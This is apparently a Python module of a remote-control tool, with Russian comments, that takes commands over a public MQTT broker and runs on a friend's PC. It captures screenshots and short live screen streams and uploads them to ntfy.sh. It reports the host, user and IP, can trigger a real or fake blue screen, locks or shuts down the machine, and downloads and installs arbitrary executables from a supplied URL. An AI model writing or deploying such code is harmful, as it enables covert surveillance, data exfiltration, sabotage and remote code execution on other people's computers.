# -*- coding: utf-8 -*-
"""Онлайн-снимок через перезапись файла: каждая часть — отдельный файл.

Порт 80-го типа: браузер не ограничен CORS для <img>, а имя файла
всегда одно и то же, поэтому кэш отдаёт свежую картинку.
"""
import base64
import io
import json
import os
import platform
import socket
import threading
import time
import traceback
import uuid

import paho.mqtt.client as mqtt
import requests
from PIL import ImageGrab

from remote import _config_dir

BROKER = "broker.emqx.io"
PORT = 1883
HEARTBEAT = 15
MAX_WIDTH = 1280
JPEG_QUALITY = 60
MAX_SHOT_BYTES = 380 * 1024

# Один ключ — один кабинет. У друга и у тебя он одинаковый (вшит при сборке).
FILES = "https://ntfy.sh"
FILE_TOPIC = "scfile-{bucket}"


class WebRemote:
    def __init__(self, bucket, key, ui, version="", update_url="", panel_url=""):
        base = f"sc/{bucket}"
        self.bucket = bucket
        self.cmd_topic = base + "/c"
        self.st_topic = base + "/s"
        self.panel_topic = base + "/shot"
        self.key = key
        self.ui = ui
        self.version = version
        self.update_url = update_url
        self.panel_url = panel_url
        self._stop = threading.Event()
        self._last_seq = 0
        self._shot_seq = 0
        self._live = False
        self._result = "готов"
        self._shot_url = ""
        self._client = mqtt.Client(
            mqtt.CallbackAPIVersion.VERSION2,
            client_id="sc-" + uuid.uuid4().hex[:12],
        )
        self._client.reconnect_delay_set(2, 20)
        self._client.on_connect = self._on_connect
        self._client.on_message = self._on_message

    # --- mqtt ---

    def _on_connect(self, client, userdata, flags, reason_code, properties=None):
        client.subscribe(self.cmd_topic, qos=1)
        self._status()

    def _on_message(self, client, userdata, msg):
        if msg.topic == self.panel_topic:
            return
        try:
            cmd = json.loads(msg.payload.decode("utf-8", "replace"))
        except ValueError:
            return
        seq = int(cmd.get("seq") or 0)
        if seq <= self._last_seq:
            return
        self._last_seq = seq
        if cmd.get("key") != self.key:
            self._status("неверный ключ")
            return
        threading.Thread(
            target=self._run,
            args=(cmd.get("action", ""), cmd.get("arg", "")),
            daemon=True,
        ).start()

    def _publish(self, topic, payload):
        try:
            self._client.publish(topic, json.dumps(payload, ensure_ascii=False), qos=1)
        except Exception:
            pass

    def _status(self, result=None):
        if result is not None:
            self._result = result
        self._publish(self.st_topic, {
            "online": True,
            "time": int(time.time()),
            "version": self.version,
            "host": socket.gethostname(),
            "user": os.environ.get("USERNAME", "?"),
            "result": self._result,
            "last_seq": self._last_seq,
            "shot_seq": self._shot_seq,
            "shot_url": self._shot_url,
            "live": self._live,
        })

    # --- запуск ---

    def start(self):
        try:
            self._client.connect_async(BROKER, PORT, 30)
            self._client.loop_start()
        except Exception:
            traceback.print_exc()
        threading.Thread(target=self._beat, daemon=True).start()

    def _beat(self):
        while not self._stop.is_set():
            self._status()
            self._stop.wait(HEARTBEAT)

    def stop(self):
        self._stop.set()
        try:
            self._client.publish(self.st_topic,
                                 json.dumps({"online": False, "time": int(time.time()),
                                             "version": self.version}), qos=1)
            time.sleep(0.3)
            self._client.loop_stop()
            self._client.disconnect()
        except Exception:
            pass

    def offline(self):
        self.stop()

    # --- команды ---

    def _run(self, action, arg):
        try:
            if action == "screen":
                self._status("снимок экрана")
                threading.Thread(target=self._shot, daemon=True).start()
            elif action == "live":
                self._start_live()
            elif action == "fakebsod":
                self.ui.fake_bsod()
                self._status("фейковый BSOD показан")
            elif action == "bsod":
                self._status("ухожу в синий экран")
                self.ui.real_bsod()
            elif action == "lock":
                self.ui.lock()
                self._status("заблокировано")
            elif action == "say":
                self.ui.show_text(arg or "Привет!")
                self._status("сообщение показано")
            elif action == "rick":
                self.ui.rick()
                self._status("рикролл открыт")
            elif action == "info":
                self._status(self._info())
            elif action == "shutdown":
                self._status("выключаю компьютер")
                self.ui.shutdown()
            elif action == "quit":
                self._status("выхожу из приложения")
                self.ui.quit()
            elif action == "update":
                self._status("качаю обновление")
                threading.Thread(target=self._update, args=(arg,), daemon=True).start()
            else:
                self._status(f"неизвестная команда: {action}")
        except Exception as e:
            traceback.print_exc()
            self._status(f"ошибка: {e}")

    # --- скриншоты ---

    def _grab(self):
        img = ImageGrab.grab(all_screens=True)
        if img.mode != "RGB":
            img = img.convert("RGB")
        if img.width > MAX_WIDTH:
            h = round(img.height * MAX_WIDTH / img.width)
            img = img.resize((MAX_WIDTH, h))
        for quality in (JPEG_QUALITY, 50, 40):
            buf = io.BytesIO()
            img.save(buf, "JPEG", quality=quality, optimize=True)
            data = buf.getvalue()
            if len(data) <= MAX_SHOT_BYTES:
                break
            if img.width > 900:
                img = img.resize((img.width * 3 // 4, img.height * 3 // 4))
        return data

    def _shot(self):
        try:
            data = self._grab()
            # файл перезаписывается каждый раз — панель тянет его по той же
            # ссылке. Повторяем, потому что публичный файлохостинг режет
            # частые запросы.
            last_err = None
            for attempt in range(5):
                try:
                    r = requests.put(
                        f"{FILES}/{FILE_TOPIC.format(bucket=self.bucket)}",
                        data=data,
                        headers={"Filename": "screen.jpg",
                                 "Content-Type": "image/jpeg",
                                 "Connection": "close"},
                        timeout=30,
                    )
                    if r.status_code == 429:
                        time.sleep(2 + attempt * 2)
                        continue
                    r.raise_for_status()
                    url = r.json().get("attachment", {}).get("url", "")
                    if url:
                        self._shot_seq += 1
                        self._shot_url = url
                        self._status(f"снимок готов ({self._shot_seq})")
                        return
                except Exception as e:
                    last_err = e
                    time.sleep(2)
            raise RuntimeError(last_err or "не удалось отправить снимок")
        except Exception as e:
            traceback.print_exc()
            self._status(f"скриншот не вышел: {e}")

    def _start_live(self, frames=6, period=1.3):
        if self._live:
            self._status("трансляция уже идёт")
            return

        def worker():
            self._live = True
            self._status("трансляция идёт")
            try:
                for _ in range(frames):
                    if self._stop.is_set():
                        break
                    self._shot()
                    time.sleep(period)
            finally:
                self._live = False
                self._status("трансляция закончена")

        threading.Thread(target=worker, daemon=True).start()

    # --- обновление по ссылке ---

    def _update(self, url):
        try:
            if not url:
                self._status("пришли ссылку на exe")
                return
            r = requests.get(url, timeout=180, allow_redirects=True)
            r.raise_for_status()
            data = r.content
            if not data.startswith(b"MZ") or len(data) < 1024 * 1024:
                raise RuntimeError("файл не похож на exe")
            dst = os.path.join(_config_dir(), "web_update.exe")
            with open(dst, "wb") as f:
                f.write(data)
            self._status(f"обновление {len(data) / 1048576:.1f} МБ скачано")
            self.ui.install_update(dst)
        except Exception as e:
            self._status(f"обновление не вышло: {e}")

    # --- инфо ---

    def _info(self):
        try:
            ip = socket.gethostbyname(socket.gethostname())
        except OSError:
            ip = "?"
        return (
            f"Хост: {socket.gethostname()} | пользователь: "
            f"{os.environ.get('USERNAME', '?')} | ОС: {platform.platform()} | IP: {ip}"
        )
